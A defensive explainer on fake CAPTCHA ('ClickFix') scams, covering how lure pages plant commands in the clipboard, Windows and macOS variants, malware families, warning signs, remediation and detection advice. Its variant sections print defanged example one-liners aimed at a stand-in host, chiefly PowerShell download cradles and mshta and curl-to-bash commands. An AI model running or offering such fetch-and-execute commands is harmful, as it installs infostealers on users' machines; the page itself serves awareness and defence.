# Fake CAPTCHA (ClickFix)

A **fake CAPTCHA** is not a challenge to solve — it is a social-engineering trap. It wears the visual costume of a real CAPTCHA ("Verify you are human", "Confirm you are not a robot") but its goal is to convince you to **run malicious code on your own machine**, or to hand over credentials and money.

The most widespread variant is tracked as **ClickFix** (also *ClipboardFix*, *Paste-and-Run*, *FakeCAPTCHA*, *verify-to-run*). The name was popularised by Proofpoint in 2024, and by 2025 it had become one of the most common initial-access techniques, enough for MITRE ATT&CK to add a dedicated sub-technique, **T1204.004 — Malicious Copy and Paste**. It abuses a simple truth: people have learned to trust CAPTCHAs. When the "verification" step is *"Press ⌘ + Space, open Terminal, paste, press Enter"* — as in the screenshot that opens this page — the visitor is the one who executes the payload, not the attacker.

> **Golden rule — legitimate CAPTCHAs never ask you to open a terminal, press a keyboard shortcut, paste a command, install anything, or disable your antivirus.** If a verification step involves the words *Run*, *Terminal*, *PowerShell*, *CMD*, *paste*, or *Enter*, close the tab immediately.

---

## 📸 What it looks like

Here is a real capture of the macOS variant. Notice that nothing about it is a challenge — it is a set of instructions that ends with *you* executing code in a terminal.

<img src="../../assets/images/captchas/fake-captcha-example.png" alt="A fake CAPTCHA dialog titled 'To verify your request follow the instructions below', listing four steps: press Command and Space, press Space and open Terminal, press Command and V, press Enter." height="300">

Reading the screenshot line by line:

- **A spinning "checkbox" on the left.** It imitates the reCAPTCHA widget that is "still loading", so the pop-up looks like the next step of a normal check.
- **"To verify your request — follow the instructions below."** A genuine CAPTCHA is something you *complete inside the widget*. Here there is nothing to click — only text telling you what to do.
- **A numbered list of keys to press, not a task to solve.** "Press ⌘ + Space" is not verification; it opens Spotlight so you can launch an application.
- **The word *Terminal*.** The entire purpose of this page is to put a command shell in front of you.
- **"Press Cmd + V" and "Press Enter".** Bold and clearly labelled — because the page has *already* copied a command to your clipboard, and these are the steps that run it.
- **A calm, official-looking blue header.** It borrows the visual language of Google, Cloudflare and hCaptcha to lower your guard.

By the time you reach step 4, a command chosen by the attacker — not by you — is executed with your user rights. That is the whole trick.

### What the pasted text usually looks like

The copied command is often padded so the victim only sees a harmless-looking tail. The Windows *Run* box shows a single short line, and the real command is pushed out of view:

```text
powershell -w h -c "iwr hxxps://evil[.]example/a | iex"                              # ✅ I am not a robot - reCAPTCHA Verification ID: 7421
```

Everything after `#` is a comment, so it does nothing. Its only job is to be the part you see. Other tricks include long runs of spaces, base64 blobs and look-alike Unicode characters.

---

## 🕵️ What it actually is

| Property | Real CAPTCHA | Fake CAPTCHA (ClickFix) |
|----------|--------------|--------------------------|
| Purpose | Prove a human is present | Make the victim execute malware |
| Interaction | Click a checkbox, pick images, drag a slider, type text | Follow text instructions / paste a command |
| Input | Inside the widget | Operating system, terminal or "Run" dialog |
| Payload | A verification token | A PowerShell / shell one-liner |
| Outcome | Form unlocks | Malware runs with your user rights |

Behind the overlay is nothing but HTML, CSS and JavaScript. The page **writes a command to your clipboard** (`navigator.clipboard.writeText(...)` or the older `document.execCommand('copy')`), usually the moment you click the fake checkbox, then shows friendly, numbered instructions to paste it and press Enter "to complete the verification". Browsers allow pages to write to the clipboard after a click without any prompt, which is why the trick works.

---

## ⚠️ Why you should be wary of it

Fake CAPTCHA pages are dangerous precisely because they turn the victim into the delivery mechanism:

- **It runs real code with your privileges.** The pasted command is executed by *your* shell, under *your* account. It can read your files, your keychain and your browser data.
- **It bypasses the browser sandbox.** A normal web page is trapped inside the browser. A command run in Terminal or the Windows *Run* dialog is not — it has the same rights you do.
- **It walks past many antivirus tools.** Because the user deliberately launched the process, and because it abuses built-in "living-off-the-land" binaries (`powershell`, `mshta`, `curl`, `osascript`), it frequently slips through signature-based detection.
- **It targets credentials and money.** The dominant payloads are **infostealers** that loot saved passwords, session cookies (which let attackers skip MFA), crypto wallets, and password-manager vaults.
- **Session cookies = instant account takeover.** Stealing cookies lets an attacker log into your email, cloud and banking sessions *without* your password or a second factor.
- **It leads to ransomware.** Initial access from ClickFix is regularly sold onward to ransomware affiliates.
- **It spreads faster than patches.** Campaigns appear on malvertising, SEO-poisoned "download" and "how-to-fix" pages, compromised WordPress sites, and even as fake GitHub issues — often within hours of a news event.
- **It is cheap and scalable.** No exploit, no zero-day. Just a page and a clipboard.
- **The instruction is irreversible.** One paste is enough. There is no "undo" and no confirmation prompt.

In short: a normal phishing site steals what you *type*. A fake CAPTCHA steals what you *run*.

---

## 🧠 How the attack works (the kill chain)

```
[ Victim lands on a page ]          malvertising / SEO poisoning / compromised site
            │
            ▼
[ Fake CAPTCHA overlay appears ]    "Verify you are human — follow the steps below"
            │
            ▼
[ Page writes a command to the clipboard ]   navigator.clipboard.writeText("powershell ...")
            │
            ▼
[ Victim opens Run / Terminal and pastes ]    the UI tells them the exact keys to press
            │
            ▼
[ Payload downloads a second stage ]          curl / iwr / mshta / WebClient.DownloadString
            │
            ▼
[ Infostealer / RAT runs ]          exfiltrates credentials, cookies, wallets & files
            │
            ▼
[ Persistence + resale ]            scheduled tasks / LaunchAgents → ransomware affiliates
```

Typical first stage is deliberately boring: a one-liner that fetches and executes a second-stage script. The second stage is where the theft happens.

---

## 🖥️ Platform variants

### Windows
The overlay asks the visitor to press **Windows + R**, paste into the *Run* dialog (or `Win + X` → Terminal), and hit Enter.

```text
mshta hxxps://evil[.]example/payload.hta
```

```text
powershell -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('hxxps://evil[.]example/s.ps1')"
```

```text
conhost.exe --headless cmd /c curl -s hxxps://evil[.]example/x | cmd
```

### macOS
The overlay walks the user through **⌘ + Space → Terminal → ⌘ + V → Enter** — exactly the sequence shown at the top of this page.

```bash
curl -fsSL hxxps://evil[.]example/s.sh | bash
```

```bash
echo "BASE64_BLOB" | base64 -d | bash
```

```bash
osascript -e 'do shell script "..." with administrator privileges'
```

The `osascript` form is a favourite because it pops a **real-looking macOS password prompt**, training the victim to hand over admin rights.

### FileFix (Explorer address bar)
A 2025 spin-off described by researcher mr.d0x. Instead of the *Run* dialog, the page opens a file-upload window and asks you to paste a "file path" into the **File Explorer address bar** (`Ctrl + L`, `Ctrl + V`, `Enter`). The pasted text is again a command padded with spaces and a fake path at the end. Explorer runs it like the *Run* box would. Blocking `Win + R` does not stop this variant.

### Lure themes beyond "I'm not a robot"
The same paste-and-run step appears under other disguises:

- **"Fix the error"** — a fake browser update, a font that "failed to load", a broken document preview or a Word / Chrome error page.
- **Fake meeting pages** — Google Meet, Zoom or Teams "your microphone/camera is blocked, run this fix".
- **Fake Cloudflare / DDoS-protection interstitials** on compromised websites.
- **Fake support / "verify your account" pages** on Discord, Telegram and gaming sites.

### Browser / OS-independent
Some variants copy a **wallet address** instead of a command, so a crypto withdrawal pastes the attacker's wallet (clipboard hijacking). Others copy a `<script>` or a `javascript:` snippet and tell you to paste it into the browser **DevTools console**. The logic is the same ("you run it"), only the target is the console instead of the shell, and it is commonly used to hijack social-media and gaming accounts.

---

## 🚩 Recognition signals — how to spot it in two seconds

- **A checklist of keyboard shortcuts.** "Press ⌘ + Space", "Press Windows + R", "Paste", "Press Enter". No real CAPTCHA ever does this.
- **It talks about the terminal.** Any mention of *Terminal*, *PowerShell*, *CMD*, *Console*, *Run dialog*, *command*.
- **The clipboard is not empty.** You press paste and text appears that you never copied.
- **Instructions to disable protection.** "Temporarily turn off your antivirus / firewall to verify."
- **Secrecy and urgency.** "Do not close this window", "complete verification within 30 seconds".
- **Requests for secrets.** Seed phrases, recovery words, passwords, 2FA codes, a "verification payment".
- **Weird or freshly registered domain.** Long random subdomains, typosquats of a known brand, or a CAPTCHA that appears on a site that never used one.
- **It is *outside* the page's normal UI.** The overlay does not belong to the site's brand or design system.
- **No actual checkbox.** There is nothing to click except the instructions themselves.

If a "CAPTCHA" asks you to *do* something rather than *click* something, treat it as hostile.

---

## 🧬 Malware families and campaigns

| Payload family | Platform | Typical role |
|----------------|----------|--------------|
| **Lumma Stealer** | Windows | Credentials, cookies, crypto wallets — the most common ClickFix payload (its infrastructure was disrupted in May 2025, but the operation resurfaced) |
| **Rhadamanthys** | Windows | Stealer with modular, polished campaigns |
| **Vidar / RedLine** | Windows | Long-running infostealers (RedLine infra was disrupted in 2024) |
| **DeerStealer** | Windows | Stealer distributed via fake "fix" and CAPTCHA pages |
| **Hijack Loader / IDAT Loader** | Windows | Loader that delivers follow-on stealers and RATs |
| **NetSupport RAT, SectopRAT, DCRat** | Windows | Remote access and control |
| **Atomic Stealer (AMOS), Odyssey Stealer** | macOS | Steals Keychain, crypto wallets, browser data; often asks for your login password via a fake dialog |
| **Ransomware affiliates** | Windows | Buy ClickFix initial access and deploy ransomware |

Documented activity has impersonated **Google's "I'm not a robot"** widget, **Cloudflare Turnstile**, and generic "human verification" pages. The technique is used both by commodity crime groups and by state-sponsored actors. Campaign waves in 2024–2025 leaned heavily on **Google Ads malvertising** and **SEO poisoning**, including fake captcha pages served through abused GitHub repositories and comments.

*(Threat names and attribution shift constantly — treat this as orientation, not a fixed list.)*

---

## 🛡️ How to protect yourself

- **Never paste a command you do not fully understand.** If you cannot explain what every part of it does, do not run it.
- **Remember the rule:** real CAPTCHAs only need clicks, taps or typing *inside the widget*.
- **Treat your clipboard as hostile.** If you did not copy something, do not paste it into a terminal or the Run dialog.
- **Check the address bar** before interacting, and prefer typing the domain yourself over clicking search ads for popular software.
- **Use an ad/tracker blocker** (for example uBlock Origin) and a reputable DNS filter — many malvertising chains die at this step.
- **Keep the OS and browser updated**, and use an **EDR/antivirus** that flags script-based execution rather than relying on signatures alone.
- **Adopt phishing-resistant MFA** (passkeys / hardware keys). Stolen session cookies are still a risk, so also review active sessions regularly.
- **Use a password manager** and store seed phrases **offline**, never in a browser or a note.
- **Check what is in your clipboard first.** If you are unsure, paste into a plain text editor (Notepad, TextEdit), never into a terminal. You will often see a `powershell`, `curl` or `mshta` line you never copied.
- **Remember: there is no patch for this.** Paste-and-run pages exploit *trust*, not a software bug, so updates alone will not save you. Awareness plus the controls above will.
- **Report pages** to the brand being impersonated, the hosting provider and the registrar.

### Quick self-check

Ask these three questions before you "verify":

1. Did the page ask me to open a **terminal / Run dialog**? → **Stop.**
2. Did I copy this text, or did the page put it in my clipboard? → **Stop.**
3. Does the instruction require **admin rights or disabling protection**? → **Stop.**

---

## 🚑 If you already ran it

Act quickly and in this order. Do not reuse the potentially infected machine for password changes.

1. **Disconnect from the network.** Pull the Wi-Fi / unplug Ethernet to stop exfiltration.
2. **From a *clean* device, change your passwords** — email first, then banking, cloud and social accounts.
3. **Revoke active sessions and tokens** in Google/Microsoft/Apple and any other providers, then re-enable MFA.
4. **Move crypto funds** from any wallet whose keys or seed existed on the machine.
5. **Find out what was actually run.**
   - Windows: the *Run* dialog history is stored in `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`. PowerShell history is in `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`.
   - macOS: check `~/.zsh_history` (or `~/.bash_history`) for the pasted line.
   - Note the domains in the command. They are the first indicators to block and report.
6. **Scan and inspect the host** for persistence:
   - Windows: Task Scheduler, `Run`/`RunOnce` registry keys, Startup folder, services, `%TEMP%` scripts.
   - macOS: **Login Items**, `~/Library/LaunchAgents`, `/Library/LaunchDaemons`, `~/Library/Application Support` scripts.
7. **Contain at the network level** and check for outbound connections to unknown hosts.
8. **When in doubt, reinstall the OS** from clean media — for a confirmed stealer infection, this is often the only safe option.
9. **Report it:** your bank and email provider, your country's CERT, and the brand being impersonated.
10. **Keep evidence** (the URL, screenshots, downloaded files) for incident handling.

---

## 🧯 For IT and security teams

ClickFix has no exploit to patch, so defence is about removing the paste-and-run path and detecting it when it happens.

**Reduce the attack surface**

- **Restrict the *Run* dialog** for users who do not need it (Group Policy: *Remove Run menu from Start Menu* / `NoRun`). It also disables `Win + R`. Remember that FileFix uses the Explorer address bar instead.
- **Restrict script hosts**: PowerShell *Constrained Language Mode*, AppLocker / WDAC rules for `mshta.exe`, `wscript.exe`, `cscript.exe`, and blocking `.hta` execution where it is not used.
- **Enable Microsoft Defender ASR rules**, especially *Block execution of potentially obfuscated scripts* and *Block JavaScript or VBScript from launching downloaded executable content*.
- **Use DNS / web filtering** to block newly registered domains, which carry most lure pages.

**Detect it**

- **Process lineage:** `explorer.exe` → `powershell.exe` / `mshta.exe` / `cmd.exe` / `curl.exe` with a URL on the command line is the classic ClickFix pattern (the *Run* dialog and the address bar are hosted by Explorer).
- **Command-line content:** download cradles (`iwr`, `iex`, `DownloadString`, `curl ... | iex`), hidden windows (`-w h`, `-WindowStyle Hidden`), and fake "verification" comments such as `# ✅ ... Verification ID`.
- **New `RunMRU` values** containing `powershell`, `mshta`, `http` or `curl`.
- **macOS:** `Terminal` → `curl | bash` / `osascript` chains, and unexpected new LaunchAgents.
- **Enable PowerShell Script Block Logging** (Event ID 4104) so the de-obfuscated script is recorded.

**Train people with the real thing.** Show staff a screenshot like the one at the top of this page. Recognising the pattern once is the most effective control.

---

## 🏢 For site owners and brands being impersonated

- **Check your own site first.** Many lures are injected into hacked WordPress and other CMS sites. Look for unknown `<script>` tags, injected plugins, and code that calls `navigator.clipboard.writeText`.
- **Monitor for brand abuse:** typosquats, look-alike domains, "verify you are human" pages using your logo or widget styling.
- **Harden email:** SPF, DKIM and DMARC (`p=reject`) to reduce spoofing in lure delivery.
- **Watch ad and search inventory** for malvertising on your brand keywords.
- **File takedowns** with hosts, registrars and ad networks, and publish a short "we will never ask you to run a command" page.
- **Train staff** that no support agent, browser or CAPTCHA will ever ask them to paste a command into Terminal or the Run dialog.

---

## 📂 References

| Topic | Source |
|-------|--------|
| ClickFix social-engineering technique | [MITRE ATT&CK — Malicious Copy and Paste (T1204.004)](https://attack.mitre.org/techniques/T1204/004/) |
| Parent technique | [MITRE ATT&CK — User Execution (T1204)](https://attack.mitre.org/techniques/T1204/) |
| Command & scripting interpreters used by payloads | [MITRE ATT&CK — T1059](https://attack.mitre.org/techniques/T1059/) |
| Malvertising / SEO-poisoned "fix" pages | [Microsoft Threat Intelligence blog](https://www.microsoft.com/en-us/security/blog/) |
| Infostealer landscape (Lumma, RedLine, etc.) | [Malwarebytes Labs](https://www.malwarebytes.com/blog) |
| FileFix variant (Explorer address bar) | [mr.d0x — FileFix](https://mrd0x.com/filefix-clickfix-alternative/) |
| Attack surface reduction rules | [Microsoft Learn — ASR rules reference](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference) |
| macOS paste-and-run attacks | [Objective-See — "Fake CAPTCHA" writeups](https://objective-see.org/blog.html) |

---

## ⚠️ Notes & operational recommendations

- **This page is defensive.** Its purpose is to help people recognise and avoid a scam — not to build one.
- **Never test payloads from an unknown page**, even in a "sandbox", unless it is an isolated VM you intend to throw away.
- **Fake CAPTCHA is not a CAPTCHA type you "solve"** — there is nothing to solve. The only correct response is to close the tab and, if you already interacted, treat it as a security incident.
- **Report, don't repost.** When you find a live page, report it to the impersonated brand and your CERT instead of sharing the link.
